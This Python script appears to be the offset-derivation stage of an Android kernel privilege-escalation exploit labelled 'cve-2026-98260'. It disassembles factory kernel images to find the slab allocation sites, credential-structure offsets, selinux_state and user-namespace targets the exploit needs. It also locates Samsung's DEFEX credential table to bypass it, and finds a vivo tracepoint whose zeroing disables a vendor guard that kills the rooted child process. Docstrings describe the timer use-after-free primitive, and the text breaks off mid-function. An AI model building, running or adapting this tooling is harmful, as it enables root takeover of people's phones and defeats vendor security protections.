#!/usr/bin/env python3
"""
Derive Chillet's Laboratory conf constants from a factory kernel Image + vendor_boot.img.

Every value this writes is re-derivable by hand with the procedure in SKILL.md
(F3-F5).  The point of the script is to do the mechanical part - disassembly,
BTF, ELF data reads - and to refuse to write a conf when a critical constant
could not be established.

Usage:
  python3 derive_conf.py \
    --image Image \
    --vendor-boot vendor_boot.img \
    --device "OPPO Reno 16F" \
    --output conf/cve-2026-98260/<banner>.conf

Samsung factory artifacts may be raw or compressed Images, boot.img files, or
vendor_boot.img.lz4 files.  --vmlinux is optional; the script reconstructs it
with vmlinux-to-elf when only an Image is supplied:

  python3 derive_conf.py \
    --image Image --vendor-boot vendor_boot.img.lz4 \
    --samsung --device "Galaxy S24 FE" --device-model SM-S721B \
    --android-release 17

--inspect-samsung prints the banner, allocation sites, symbols and DEFEX table
without requiring BTF or writing a conf.  Full derivation still refuses to
write a profile when BTF is absent.

--release defaults to the banner found in the Image itself, which is the only
value `uname -r` will ever match; do not pass it unless the Image is stripped
of its banner (the script warns when the two disagree).
"""

import argparse
import gzip
import os
import re
import shutil
import struct
import subprocess
import sys
import tempfile
import zlib
from pathlib import Path

# conf keys the loader in p7a/timer_p7a.c refuses to run without and that have
# no default in conf_defaults().  A generated file missing any of these is
# dead on arrival, so the script checks for them before it exits 0.
REQUIRED_BY_LOADER = (
    'timer_site',
    'copy_process_low21',
    'task_alloc_bytes',
    'task_cred_off',
    'cred_req',
    'cred_alloc',
    'cred_uid_off',
    'selinux_state',
    'root_user',
    'init_user_ns',
    'init_ucounts',
    'init_groups',
    'ksu_kmi',
)

# The CVE this script derives profiles for; the merged binary picks its
# endgame from a conf's `exploit` key, and the app groups profiles by it.
EXPLOIT = 'cve-2026-98260'

# Keep this in sync with SAMSUNG_MANAGER_PACKAGE in p7a/timer_p7a.c.
SAMSUNG_MANAGER_PACKAGE = 'me.weishu.kernelsu'


class DeriveError(Exception):
    pass


def run(cmd, check=True):
    try:
        result = subprocess.run(cmd, capture_output=True, text=True)
    except OSError as exc:
        raise DeriveError(f"{cmd[0]}: {exc}") from exc
    if result.returncode != 0:
        msg = f"{cmd[0]}: {result.stderr.strip()[:400]}"
        if check:
            raise DeriveError(msg)
        print(f"[warn] {msg}", file=sys.stderr)
    return result.stdout


# ---------------------------------------------------------------------------
# Factory artifact preparation
# ---------------------------------------------------------------------------

def _magic(path, length=8):
    try:
        with open(path, 'rb') as f:
            return f.read(length)
    except OSError as exc:
        raise DeriveError(f"cannot read {path}: {exc}") from exc


def materialize_artifact(source, destination):
    """
    Return a path to an unpacked artifact, transparently handling the gzip/LZ4
    wrappers Samsung uses for boot.img and vendor_boot.img.

    Detection is by magic, not by the filename: Frija/SamMobile outputs are
    commonly named *.img.lz4, while OTA extraction tools sometimes drop the
    suffix.  Raw Android boot images and raw ARM64 Images are copied only when
    needed; callers decide which kind of payload they expect afterwards.
    """
    source = Path(source)
    destination = Path(destination)
    if source.resolve() == destination.resolve():
        return str(source)
    head = _magic(source)
    if head.startswith(b'\x1f\x8b'):
        print(f"[+] decompressing gzip artifact: {source}")
        destination.parent.mkdir(parents=True, exist_ok=True)
        try:
            destination.write_bytes(gzip.decompress(source.read_bytes()))
        except (OSError, EOFError, zlib.error) as exc:
            raise DeriveError(f"gzip: {exc}") from exc
    elif head[:4] in (b'\x04\x22\x4d\x18', b'\x02\x21\x4c\x18'):
        print(f"[+] decompressing LZ4 artifact: {source}")
        destination.parent.mkdir(parents=True, exist_ok=True)
        try:
            result = subprocess.run(['lz4', '-d', '-f', str(source),
                                     str(destination)],
                                    capture_output=True, text=True)
        except OSError as exc:
            raise DeriveError(f"lz4: {exc}") from exc
        if result.returncode != 0:
            raise DeriveError(f"lz4: {result.stderr.strip()[:400]}")
    else:
        destination.parent.mkdir(parents=True, exist_ok=True)
        try:
            shutil.copyfile(source, destination)
        except OSError as exc:
            raise DeriveError(f"copy {source}: {exc}") from exc
    return str(destination)


def unpack_android_boot(boot_img, workdir):
    """Unpack an Android boot.img and return its (possibly wrapped) kernel."""
    boot_img = Path(boot_img)
    if _magic(boot_img, 8) != b'ANDROID!':
        raise DeriveError(f"not an Android boot image: {boot_img}")
    outdir = Path(workdir) / 'boot-unpacked'
    outdir.mkdir(parents=True, exist_ok=True)
    run(['unpack_bootimg', '--boot_img', str(boot_img), '--out', str(outdir)])
    kernel = outdir / 'kernel'
    if not kernel.is_file():
        raise DeriveError(f"unpack_bootimg produced no kernel in {outdir}")
    return kernel


def materialize_kernel(source, workdir):
    """
    Return a raw ARM64 Image from a raw Image, boot.img, gzip kernel or LZ4
    kernel.  vmlinux-to-elf and the BTF carver both require this unwrapped form.
    """
    source = Path(source)
    if _magic(source, 8) == b'ANDROID!':
        source = unpack_android_boot(source, workdir)
    head = _magic(source, 64)
    if len(head) >= 60 and head[56:60] == b'ARMd':
        return str(source)
    out = Path(workdir) / 'Image'
    materialize_artifact(source, out)
    if len(_magic(out, 64)) < 60 or _magic(out, 64)[56:60] != b'ARMd':
        raise DeriveError(f"{source} did not decompress to a raw ARM64 Image")
    return str(out)


def prepare_inputs(args):
    """
    Normalize the CLI inputs once, before any derivation.

    --vmlinux is now optional.  Given only --image or --boot-img, the script
    reconstructs kallsyms with vmlinux-to-elf in --workdir.  This is especially
    useful for Samsung factory artifacts, which frequently contain only Image
    and btf.bin, not a ready-made vmlinux ELF.
    """
    workdir = Path(args.workdir)
    workdir.mkdir(parents=True, exist_ok=True)

    if args.boot_img:
        boot = materialize_artifact(args.boot_img, workdir / 'boot.img')
        args.image = materialize_kernel(boot, workdir)
    elif args.image:
        args.image = materialize_kernel(args.image, workdir)

    if not args.vmlinux:
        if not args.image:
            raise DeriveError("pass --vmlinux, --image or --boot-img")
        args.vmlinux = str(workdir / 'vmlinux.elf')
        print(f"[+] reconstructing kallsyms: {args.image} -> {args.vmlinux}")
        run(['vmlinux-to-elf', args.image, args.vmlinux])
        if not Path(args.vmlinux).is_file():
            raise DeriveError("vmlinux-to-elf did not produce an ELF file")

    if args.samsung:
        if bool(args.device_model) != bool(args.android_release):
            raise DeriveError("Samsung device_model and android_release must "
                              "be supplied together; the app requires both "
                              "for an identity-pinned profile")
        if not (args.device_model or args.device):
            print("[!] Samsung mode: pass --device-model (for example "
                  "SM-S721B) when sibling models share a banner",
                  file=sys.stderr)
    return args


# ---------------------------------------------------------------------------
# ELF access
# ---------------------------------------------------------------------------

def elf_sections(path):
    """[(name, vaddr, file_offset, size, type)] from readelf -SW."""
    out = run(['readelf', '-SW', path])
    sections = []
    for line in out.splitlines():
        m = re.match(r'\s*\[\s*\d+\]\s+(\S+)\s+(\S+)\s+([0-9a-f]+)\s+'
                     r'([0-9a-f]+)\s+([0-9a-f]+)', line)
        if m:
            sections.append((m.group(1), int(m.group(3), 16),
                             int(m.group(4), 16), int(m.group(5), 16),
                             m.group(2)))
    return sections


def read_va(path, sections, va, size):
    """
    Read `size` bytes at virtual address `va`.

    This replaces `llvm-objdump -s --start-address`, which dumps from the start
    of the enclosing section on a vmlinux-to-elf reconstruction (it has a single
    .kernel section and no section headers to range against), so every address
    lookup silently returned the ELF header instead of the symbol.
    """
    for name, vaddr, offset, length, stype in sections:
        if vaddr <= va < vaddr + length:
            if stype == 'NOBITS':
                return b'\0' * size
            with open(path, 'rb') as f:
                f.seek(offset + (va - vaddr))
                return f.read(size)
    raise DeriveError(f"0x{va:x} is not inside any section of {path}")


def read_u32(path, sections, va):
    return int.from_bytes(read_va(path, sections, va, 4), 'little')


def read_cstr(path, sections, va, limit=256):
    raw = read_va(path, sections, va, limit)
    return raw.split(b'\0')[0].decode('latin1')


# ---------------------------------------------------------------------------
# Symbols
# ---------------------------------------------------------------------------

def get_symbols(path):
    """name -> address, from a single nm invocation."""
    out = run(['nm', '--defined-only', '-n', path])
    symbols = {}
    for line in out.splitlines():
        parts = line.split()
        if len(parts) >= 3:
            try:
                symbols[parts[-1]] = int(parts[0], 16)
            except ValueError:
                continue
    return symbols


def get_symbol_sizes(path):
    """name -> size, from a single nm -S invocation (not one call per name)."""
    out = run(['nm', '-S', '--defined-only', path])
    sizes = {}
    for line in out.splitlines():
        parts = line.split()
        if len(parts) >= 4:
            try:
                sizes[parts[-1]] = int(parts[1], 16)
            except ValueError:
                continue
    return sizes


def _scan_module_names(paths):
    """Module names from ramdisk blobs (raw or LZ4) and .ko files."""
    names = set()
    for path in paths:
        if path.endswith('.ko'):
            names.add(os.path.basename(path))
        try:
            data = Path(path).read_bytes()
        except OSError:
            continue
        if data[:4] in (b'\x04\x22\x4d\x18', b'\x02\x21\x4c\x18'):
            try:
                res = subprocess.run(['lz4', '-d', '-c', path],
                                     capture_output=True)
                if res.returncode == 0:
                    data = res.stdout
            except OSError:
                continue
        for m in re.finditer(rb'([A-Za-z0-9_-]+\.ko)(?:\x00|\s|$)',
                             data):
            names.add(m.group(1).decode('ascii'))
    return names


def vendor_boot_modules(vendor_boot_img):
    """
    Module names in vendor_boot's vendor_ramdisk (for vivo vendor guard
    detection).  Handles raw or LZ4-compressed cpio blobs without unpacking
    them: module filenames are plain ASCII inside the archive.
    """
    if not vendor_boot_img:
        return set()
    if not os.path.exists(vendor_boot_img):
        raise DeriveError(f"vendor_boot path does not exist: "
                          f"{vendor_boot_img}")
    if os.path.isdir(vendor_boot_img):
        entries = []
        for root, _dirs, files in os.walk(vendor_boot_img):
            for f in files:
                if 'ramdisk' in f or f.endswith('.ko'):
                    entries.append(os.path.join(root, f))
        return _scan_module_names(entries)
    with tempfile.TemporaryDirectory() as tmpdir:
        unpacked = materialize_artifact(vendor_boot_img,
                                        os.path.join(tmpdir,
                                                     'vendor_boot.img'))
        out_dir = os.path.join(tmpdir, 'unpacked')
        os.mkdir(out_dir)
        result = subprocess.run(
            ['unpack_bootimg', '--boot_img', unpacked, '--out', out_dir],
            capture_output=True, text=True)
        if result.returncode != 0:
            raise DeriveError(f"unpack_bootimg: "
                              f"{result.stderr.strip()[:400]}")
        entries = []
        for fname in os.listdir(out_dir):
            if 'ramdisk' in fname or fname.endswith('.ko'):
                entries.append(os.path.join(out_dir, fname))
        return _scan_module_names(entries)


def add_vivo_vendor_fields(conf, symbols, args, btf, mods=None):
    """Populate the optional vivo vendor guard fields from kallsyms."""
    found = []
    tp = symbols.get('__tracepoint_sys_exit')
    if tp:
        # struct tracepoint.funcs is 0x48 on 6.6/6.12 but 0x40 on 6.1
        # (no probestub field), so take the offset from BTF rather than
        # hardcoding it.  Zeroing it stops vr.ko's sys_exit probe loop that
        # kills the uid-0 child before it can report.
        tp_funcs_off = btf.get('tracepoint', {}).get('funcs')
        if tp_funcs_off is None:
            raise DeriveError("vivo profile: BTF has no tracepoint.funcs")
        conf['vr_tp_sys_exit_funcs'] = tp + tp_funcs_off
        found.append('vr_tp_sys_exit_funcs')
    for key, sym in (('sig_enforce', 'sig_enforce'),
                     ('module_blacklist', 'module_blacklist'),
                     ('kptr_restrict', 'kptr_restrict'),
                     ('perf_event_paranoid', 'sysctl_perf_event_paranoid')):
        if symbols.get(sym):
            conf[key] = symbols[sym]
            found.append(key)
    if mods is None:
        mods = vendor_boot_modules(args.vendor_boot)
    if 'hooks_defend.ko' in mods:
        for key, sym in (('module_notify_list', 'module_notify_list'),
                         ('modules', 'modules'),
                         ('load_module', 'load_module')):
            if symbols.get(sym):
                conf[key] = symbols[sym]
                found.append(key)
    if not conf.get('vr_tp_sys_exit_funcs'):
        raise DeriveError("vivo profile: __tracepoint_sys_exit missing")
    print("[+] vivo vendor fields: " + ", ".join(found))


# ---------------------------------------------------------------------------
# Disassembly
# ---------------------------------------------------------------------------

INSNS_RE = re.compile(r'^\s*([0-9a-f]+):\s+(\S+)\s*(.*)$')
IMM_RE = re.compile(r'#(-?0x[0-9a-f]+|-?\d+)')


def parse_insns(asm_text):
    """
    [(addr, mnemonic, operands)] from llvm-objdump -d.

    The anchor is the address at the start of a *stripped* line, because
    objdump emits `ffffffc0803634fc:\tbl\t...` with no leading whitespace.
    """
    insns = []
    for line in asm_text.splitlines():
        m = INSNS_RE.match(line)
        if m:
            insns.append((int(m.group(1), 16), m.group(2), m.group(3).strip()))
    return insns


def disassemble_at(path, addr, length):
    out = run(['llvm-objdump', '-d', '--no-show-raw-insn',
               f'--start-address=0x{addr:016x}',
               f'--stop-address=0x{addr + length:016x}', path], check=False)
    return parse_insns(out)


def adrp_target(ops):
    """The page address from `adrp xN, 0x...` (objdump resolves it)."""
    m = re.search(r'0x([0-9a-f]{6,})', ops)
    return int(m.group(1), 16) if m else None


def immediate(ops):
    m = IMM_RE.search(ops)
    return int(m.group(1), 0) if m else None


def resolve_cachep_before(insns, bl_index, cachep_addr):
    """
    True when x0 at the bl was built from cachep_addr.

    Replays the window forward so an adrp that feeds a later ldr is resolved
    before it is used.  The original script accepted the first
    kmem_cache_alloc bl in the function regardless of its argument, so a
    function that allocates two different caches would return the wrong
    return address.
    """
    reg = {}
    for i in range(max(0, bl_index - 24), bl_index):
        _, mnem, ops = insns[i]
        if mnem == 'adrp':
            m = re.match(r'(x\d+),', ops)
            if m:
                reg[m.group(1)] = adrp_target(ops)
        elif mnem == 'add':
            m = re.match(r'(x\d+),\s*(x\d+),\s*#(0x[0-9a-f]+|\d+)', ops)
            if m:
                base = reg.get(m.group(2))
                if base is not None:
                    reg[m.group(1)] = base + int(m.group(3), 0)
        elif mnem == 'ldr':
            m = re.match(r'(x\d+),\s*\[(x\d+)(?:,\s*#(0x[0-9a-f]+|\d+))?\]',
                         ops)
            if m:
                base = reg.get(m.group(2))
                if base is not None:
                    reg[m.group(1)] = base + (int(m.group(3), 0)
                                              if m.group(3) else 0)
        elif mnem == 'mov':
            # Older Samsung kernels load the cache pointer into x8 and then
            # use `mov x0, x8`; without modelling this copy the call looked
            # unrelated to task_struct_cachep and copy_process_low21 failed.
            m = re.match(r'([xw]\d+),\s*([xw]\d+)', ops)
            if m:
                dst = 'x' + m.group(1)[1:]
                src = 'x' + m.group(2)[1:]
                reg[dst] = reg.get(src)
        elif re.match(r'[xw]0,', ops) and mnem not in ('cmp', 'cbz', 'cbnz',
                                                       'str', 'strb', 'strh'):
            # x0 was reassigned by something we do not model: the argument
            # at the bl is not the cachep we are looking for.
            reg['x0'] = None
    return reg.get('x0') == cachep_addr


def is_alloc_tag_path(insns, bl_index):
    """
    The alloc-tag profiling twin swaps current->alloc_tag around the call,
    visible as `mrs x*, SP_EL0` just before it (and a read of it shortly
    after).  The window is asymmetric on purpose: the later `mrs` in
    do_timer_create at +0x1c is unrelated epilogue state, so a symmetric
    window misclassifies the real call site on 6.12+.
    """
    window = insns[max(0, bl_index - 15): bl_index + 5]
    return any(m == 'mrs' and 'SP_EL0' in o for _, m, o in window)


def find_cache_alloc_site(path, func_addr, func_size, cachep_addr, label,
                          verbose=True):
    """
    Return address (bl + 4) of the non-profiling kmem_cache_alloc that
    allocates `cachep_addr` inside the function at func_addr.

    The alloc-tag twin allocates the *same* cachep, so the cachep dataflow
    alone cannot separate them: collect every candidate and drop the
    alloc-tag one only when a second candidate exists.  Classifying first and
    filtering afterwards loses single-candidate functions where an unrelated
    `mrs xN, SP_EL0` happens to sit in the post-call window (5.15
    do_timer_create reads SP_EL0 right after the cache alloc for the
    sigqueue).
    """
    if not func_addr or not cachep_addr:
        return None
    scan = min(max(func_size, 0x100) + 0x80, 0x4000)
    insns = disassemble_at(path, func_addr, scan)
    candidates = []
    for i, (addr, mnem, ops) in enumerate(insns):
        if mnem != 'bl' or 'kmem_cache_alloc' not in ops:
            continue
        if not resolve_cachep_before(insns, i, cachep_addr):
            if verbose:
                print(f"[!] {label}: bl at 0x{addr:x} does not load "
                      f"0x{cachep_addr:x} into x0; skipping", file=sys.stderr)
            continue
        candidates.append((addr, i))
    if not candidates:
        return None
    if len(candidates) > 1:
        plain = [c for c in candidates if not is_alloc_tag_path(insns, c[1])]
        if plain:
            candidates = plain
    return candidates[0][0] + 4


def find_cred_req(path, symbols, sizes, btf_size):
    """
    sizeof(struct cred) from cred_init's `mov w1, #imm`.

    BTF is authoritative for member offsets, but a vendor image can ship a
    BTF record that disagrees with the code it was built from: vivo X Fold5
    (6.1.172-android14-11-maybe-dirty) has `struct cred` size 0xb0 in BTF
    while cred_init passes 0xb8 and `prepare_creds` allocates bytes_req=0xb8.
    A profile built from the BTF size then finds no cred allocation at all
    (every other gate passes, `leak` reports recs=0), so prefer the code and
    only fall back to BTF when cred_init cannot be decoded.
    """
    addr = symbols.get('cred_init')
    if not addr:
        print("[!] cred_init not in kallsyms; cred_req keeps the BTF "
              "sizeof(cred)", file=sys.stderr)
        return btf_size
    scan = min(max(sizes.get('cred_init', 0x80), 0x60) + 0x40, 0x400)
    insns = disassemble_at(path, addr, scan)
    for i, (insn_addr, mnem, ops) in enumerate(insns):
        if mnem != 'bl' or 'kmem_cache_create' not in ops:
            continue
        for j in range(i - 1, max(-1, i - 16), -1):
            _, mnem2, ops2 = insns[j]
            if mnem2 == 'mov' and re.match(r'w1,', ops2):
                val = immediate(ops2)
                if val and 0x40 <= val <= 0x800:
                    if val != btf_size:
                        print(f"[!] cred_init allocates {val:#x} but BTF says "
                              f"{btf_size:#x}; using cred_init",
                              file=sys.stderr)
                    else:
                        print(f"[+] cred_req from cred_init: {val:#x}")
                    return val
        print(f"[!] cred_init: bl at 0x{insn_addr:x} with no `mov w1, #imm` "
              "before it; cred_req keeps the BTF sizeof(cred)",
              file=sys.stderr)
        break
    return btf_size


def find_posix_timers_cache(path, symbols, sizes):
    """
    Address of the posix_timers_cache variable, from posixtimer_init.

    The variable is `static __ro_after_init`, so LTO builds can fold its name
    into an anonymous `__timer_data.N` kallsyms entry and the name lookup
    fails while the code is unchanged.  posixtimer_init is the only writer:

        bl   __kmem_cache_create_args
        adrp xM, <page>
        ...
        str  x0, [xM, #imm]          // posix_timers_cache = cache

    The variable address (the slot the later `ldr x0, [xM, #imm]` reads), not
    the pointer stored in it, is what the alloc site resolves against.
    """
    for name in ('posixtimer_init', 'init_posix_timers',
                 'posixtimer_init_sigqueue'):
        addr = symbols.get(name)
        if not addr or name == 'posixtimer_init_sigqueue':
            continue
        insns = disassemble_at(path, addr,
                               min(max(sizes.get(name, 0x100), 0x120) + 0x40,
                                   0x800))
        for i, (_, mnem, ops) in enumerate(insns):
            if mnem != 'bl' or 'kmem_cache_create' not in ops:
                continue
            page = {}
            for _, mnem2, ops2 in insns[i + 1:i + 13]:
                if mnem2 == 'adrp':
                    m = re.match(r'(x\d+),', ops2)
                    if m:
                        page[m.group(1)] = adrp_target(ops2)
                    continue
                if (mnem2 == 'str' and
                        re.match(r'x0,\s*\[x\d+', ops2)):
                    m = re.match(r'x0,\s*\[(x\d+)(?:,\s*#(0x[0-9a-f]+|\d+))?\]',
                                 ops2)
                    if m and page.get(m.group(1)) is not None:
                        slot = page[m.group(1)] + (int(m.group(2), 0)
                                                   if m.group(2) else 0)
                        print(f"[+] posix_timers_cache recovered from {name}"
                              f" cache-create store: 0x{slot:016x}",
                              file=sys.stderr)
                        return slot
            break
    return None


def find_timer_site(path, symbols, sizes):
    cachep = symbols.get('posix_timers_cache')
    if not cachep:
        cachep = find_posix_timers_cache(path, symbols, sizes)
    if not cachep:
        raise DeriveError("posix_timers_cache not in kallsyms and not "
                          "recoverable from posixtimer_init")
    for func in ('alloc_posix_timer', 'do_timer_create'):
        site = find_cache_alloc_site(path, symbols.get(func),
                                     sizes.get(func, 0x400), cachep, 'timer')
        if site:
            print(f"[+] timer_site from {func}: 0x{site:016x}")
            return site
    raise DeriveError("timer_site: no kmem_cache_alloc(posix_timers_cache) "
                      "found in alloc_posix_timer/do_timer_create")


def find_copy_process_low21(path, symbols, sizes):
    cachep = symbols.get('task_struct_cachep')
    if not cachep:
        raise DeriveError("task_struct_cachep not in kallsyms")
    for func in ('dup_task_struct', 'copy_process'):
        site = find_cache_alloc_site(path, symbols.get(func),
                                     sizes.get(func, 0x2000), cachep, 'task')
        if site:
            low21 = site & 0x1FFFFF
            # The binary matches the page offset, not the 21-bit tail: a 6.18
            # arm64 boot folds its physical load address into the slide's low
            # bits (arch/arm64/kernel/pi/map_kernel.c).  The conf still
            # records the tail, which is what --selfcheck bounds.
            print(f"[+] copy_process_low21 from {func}: 0x{low21:x} "
                  f"(scan matches page offset 0x{site & 0xFFF:x})")
            return low21
    raise DeriveError("copy_process_low21: no kmem_cache_alloc"
                      "(task_struct_cachep) found in dup_task_struct/"
                      "copy_process")


def _first_call(insns, names):
    """Offset of the earliest `bl <name>` in `insns`, or None."""
    for addr, mnem, ops in insns:
        if mnem != 'bl':
            continue
        m = re.search(r'<([A-Za-z0-9_.]+)>', ops)
        if m and m.group(1) in names:
            return addr
    return None


def check_exec_order(path, symbols, sizes):
    """
    F1: the exec path must dequeue the process timers *after* it installs the
    new mm.

    The whole primitive is that `posix_cpu_timers_exit()` leaves a stale
    `timerqueue_node` in the freed `posix_timers_cache` slab while the mm and
    nsproxy have already been replaced, so the node stays reachable until
    `exit_itimers()` runs.  If the dequeue happens first it walks the timer
    queue of the *old* signal, and the erase the exploit needs never touches
    the reclaimed page: `hit=1`, `write mode=zero`, and the child keeps its
    uid on every plant.

    Returns (ok, detail).  `exec_mmap` is inlined on many builds, so the
    address of the new mm is taken from `exec_mmap` when it is a real symbol
    and from `membarrier_exec_mmap` (called by `exec_mmap()` right after
    `tsk->mm = mm`) when it is not.
    """
    func = symbols.get('begin_new_exec')
    if not func:
        raise DeriveError("begin_new_exec not in kallsyms; cannot check F1")
    insns = disassemble_at(path, func, sizes.get('begin_new_exec', 0x2000))
    if not insns:
        raise DeriveError("begin_new_exec disassembled empty")
    pcte = _first_call(insns, ('posix_cpu_timers_exit',))
    if pcte is None:
        return False, "posix_cpu_timers_exit not called from begin_new_exec"
    swap = _first_call(insns, ('exec_mmap',))
    if swap is None:
        swap = _first_call(insns, ('membarrier_exec_mmap',))
    if swap is None:
        return False, ("no exec_mmap/membarrier_exec_mmap call in "
                       "begin_new_exec; cannot tell when the new mm is "
                       "installed")
    if pcte < swap:
        return False, ("posix_cpu_timers_exit (+0x%x) runs before the new mm "
                       "is installed (+0x%x)" % (pcte - func, swap - func))
    return True, ("posix_cpu_timers_exit (+0x%x) runs after the new mm "
                  "(+0x%x)" % (pcte - func, swap - func))


# ---------------------------------------------------------------------------
# Samsung DEFEX
# ---------------------------------------------------------------------------

def defex_table_from_insns(insns):
    """
    Recover creds_fast_hash from get_task_creds' direct pid lookup.

    Samsung's fast path is shaped like:

        cmp   wPid, #0x8, lsl #12       // pid <= 0x8000
        b.hi  <hash-table path>
        adrp  xTable, <page>
        add   xTable, xTable, #<low12>
        add   xTable, xTable, xPid, lsl #3
        ldr   xEntry, [xTable]

    The table is an array of 8-byte pointers, so the scale must be exactly 3.
    Both the task pid and the parent pid perform this lookup; they must resolve
    to the same address.  Different addresses are ambiguous and fail closed.
    """
    candidates = set()
    for i, (_, mnem, ops) in enumerate(insns):
        cmp_match = (re.match(r'w(\d+),\s*#0x8,\s*lsl\s*#12', ops)
                     if mnem == 'cmp' else None)
        if not cmp_match:
            continue
        pid_reg = cmp_match.group(1)
        window = insns[i + 1:i + 13]
        page = None
        table_reg = None
        for _, mnem2, ops2 in window:
            if mnem2 == 'adrp':
                m = re.match(r'(x\d+),\s*', ops2)
                target = adrp_target(ops2)
                if m and target is not None:
                    table_reg = m.group(1)
                    page = target
                continue
            if (mnem2 == 'add' and table_reg and page is not None and
                    re.match(re.escape(table_reg) + r',\s*' +
                             re.escape(table_reg) + r',\s*#', ops2)):
                imm = immediate(ops2)
                if imm is not None:
                    page += imm
                continue
            index = re.match(r'(x\d+),\s*' + re.escape(table_reg or '') +
                             r',\s*x' + pid_reg + r',\s*lsl\s*#3', ops2)
            if mnem2 == 'add' and index and page is not None:
                dest = index.group(1)
                if any(m3 == 'ldr' and re.search(r'\[' + dest + r'\]', o3)
                       for _, m3, o3 in window):
                    candidates.add(page)
    if len(candidates) > 1:
        raise DeriveError("get_task_creds has ambiguous DEFEX fast-table "
                          f"addresses: {[hex(x) for x in sorted(candidates)]}")
    return next(iter(candidates)) if candidates else None


def find_defex_creds_hash(path, symbols, sizes):
    """
    Return the address of Samsung's creds_fast_hash, with two independent
    sources when available: its kallsyms name and get_task_creds dataflow.
    """
    named = symbols.get('creds_fast_hash')
    derived = None
    func = symbols.get('get_task_creds')
    if func:
        scan = min(max(sizes.get('get_task_creds', 0x400), 0x100) + 0x40,
                   0x2000)
        derived = defex_table_from_insns(disassemble_at(path, func, scan))
    elif not named:
        raise DeriveError("Samsung DEFEX: neither creds_fast_hash nor "
                          "get_task_creds is in kallsyms")

    if named and derived and named != derived:
        raise DeriveError(f"Samsung DEFEX mismatch: creds_fast_hash="
                          f"0x{named:x}, get_task_creds table=0x{derived:x}")
    if not named and not derived:
        raise DeriveError("Samsung DEFEX: get_task_creds does not contain a "
                          "recognizable pid <= 0x8000 direct-table lookup")
    value = named or derived
    if not value or value & 7:
        raise DeriveError(f"invalid Samsung DEFEX table address: {value!r}")
    source = 'kallsyms + get_task_creds' if named and derived else (
        'kallsyms' if named else 'get_task_creds')
    print(f"[+] defex_creds_hash = 0x{value:016x} (from {source})")
    return value


# ---------------------------------------------------------------------------
# BTF
# ---------------------------------------------------------------------------

def btf_from_image(image_path, workdir):
    """
    Carve the .BTF section out of a raw ARM64 Image.

    A vmlinux produced by vmlinux-to-elf has only .kernel/.bss/.symtab, so
    `bpftool btf dump file vmlinux.elf` fails.  Scan every magic occurrence and
    validate the header: an uncompressed kernel can contain the four-byte BTF
    magic in arbitrary data, and accepting the first hit can carve a bogus
    zero-length or wildly out-of-bounds blob.
    """
    data = Path(image_path).read_bytes()
    magic = b'\x9f\xeb\x01\x00'
    candidates = []
    pos = 0
    while True:
        pos = data.find(magic, pos)
        if pos < 0:
            break
        if pos + 24 <= len(data):
            (_, _, _, hdr_len, type_off, type_len, str_off, str_len) = \
                struct.unpack_from('<HBBIIIII', data, pos)
            total = hdr_len + max(type_off + type_len, str_off + str_len)
            if (hdr_len == 24 and type_len > 0 and str_len > 0 and
                    type_off == 0 and str_off >= type_len and
                    total <= len(data) - pos):
                candidates.append((pos, total))
        pos += 1
    if not candidates:
        raise DeriveError("no valid BTF section in the Image (kernel built "
                          "without CONFIG_DEBUG_INFO_BTF); Samsung legacy "
                          "images can use --inspect-samsung for "
                          "BTF-independent evidence")
    pos, total = max(candidates, key=lambda candidate: candidate[1])
    out = Path(workdir) / 'btf.bin'
    out.write_bytes(data[pos:pos + total])
    print(f"[+] carved .BTF from Image at 0x{pos:x}: {total} bytes")
    return str(out)


def find_btf(vmlinux_path, image_path, workdir):
    out = run(['readelf', '-SW', vmlinux_path])
    if '.BTF' in out:
        return vmlinux_path
    return btf_from_image(image_path, workdir)


def parse_btf_structs(btf_path):
    """
    name -> {'__size__': n, field: byte_offset}.  Keeps the largest definition
    when a name is emitted twice (vmlinux BTF and the split BTF variant).
    """
    raw = run(['bpftool', 'btf', 'dump', 'file', btf_path, 'format', 'raw'])
    structs = {}
    current = None
    size = 0
    fields = {}

    def flush():
        if not current:
            return
        prev = structs.get(current)
        if prev is None or prev.get('__size__', 0) <= size:
            structs[current] = {'__size__': size, **fields}

    for line in raw.splitlines():
        m = re.match(r"\[\d+\] (STRUCT|UNION) '([^']+)' size=(\d+)", line)
        if m:
            flush()
            current, size, fields = m.group(2), int(m.group(3)), {}
            continue
        m = re.match(r"\s+'([^']+)' type_id=\d+ bits_offset=(\d+)", line)
        if m and current:
            fields[m.group(1)] = int(m.group(2)) // 8
            continue
        if re.match(r'\[\d+\] ', line):
            flush()
            current = None

    flush()
    return structs


# ---------------------------------------------------------------------------
# LSM registration order -> selinux_blob_off
# ---------------------------------------------------------------------------

def find_config_lsm(path, sections):
    """
    The built-in CONFIG_LSM= default string, from .rodata.

    Scanned over the whole file in chunks, not section-by-section with an
    8 MB cap: on a vmlinux-to-elf reconstruction everything lands in one
    .kernel section and the string can sit tens of megabytes in, which made
    the original fall back to "no LSM order" and miscompute the blob offset.
    """
    needle = b'landlock,lockdown'
    size = 1 << 20
    overlap = len(needle) - 1
    with open(path, 'rb') as f:
        base = 0
        tail = b''
        while True:
            chunk = f.read(size)
            if not chunk:
                break
            buf = tail + chunk
            idx = buf.find(needle)
            if idx >= 0:
                candidate = buf[idx:idx + 256].split(b'\0')[0]
                text = candidate.decode('latin1')
                if re.fullmatch(r'[a-z_]+(,[a-z_]+)+', text):
                    file_off = base - len(tail) + idx
                    for _, vaddr, offset, length, stype in sections:
                        if (stype != 'NOBITS' and
                                offset <= file_off < offset + length):
                            return vaddr + (file_off - offset), text
                    return None, text
            base += len(chunk)
            tail = buf[-overlap:]
    return None, None


def find_alloc_req_off(btf):
    """
    bytes_req minus call_site in the kmem trace event, which is what the
    exploit reads at site + ALLOC_REQ_OFF.  6.18 added a `name` field ahead of
    bytes_req and moved it to 0x18; every earlier family is 0x10.

    Deriving it beats hardcoding: `--selfcheck` only accepts 0x10 or 0x18, and
    a 6.18 kernel written as 0x10 makes every task-alloc scan miss.
    """
    for name in ('trace_event_raw_kmem_cache_alloc',
                 'trace_event_raw_kmem_alloc',
                 'trace_event_raw_kmalloc'):
        ev = btf.get(name)
        if not ev:
            continue
        call_site = ev.get('call_site')
        bytes_req = ev.get('bytes_req')
        if call_site is not None and bytes_req is not None:
            off = bytes_req - call_site
            if off in (0x10, 0x18):
                print(f"[+] alloc_req_off = 0x{off:x} (from {name})")
                return off
            raise DeriveError(f"{name}: bytes_req-call_site = 0x{off:x}, "
                              f"expected 0x10 or 0x18")
    print("[!] no kmem trace event in BTF; alloc_req_off defaults to 0x10",
          file=sys.stderr)
    return 0x10


def find_selinux_blob_off(path, sections, symbols, btf):
    """
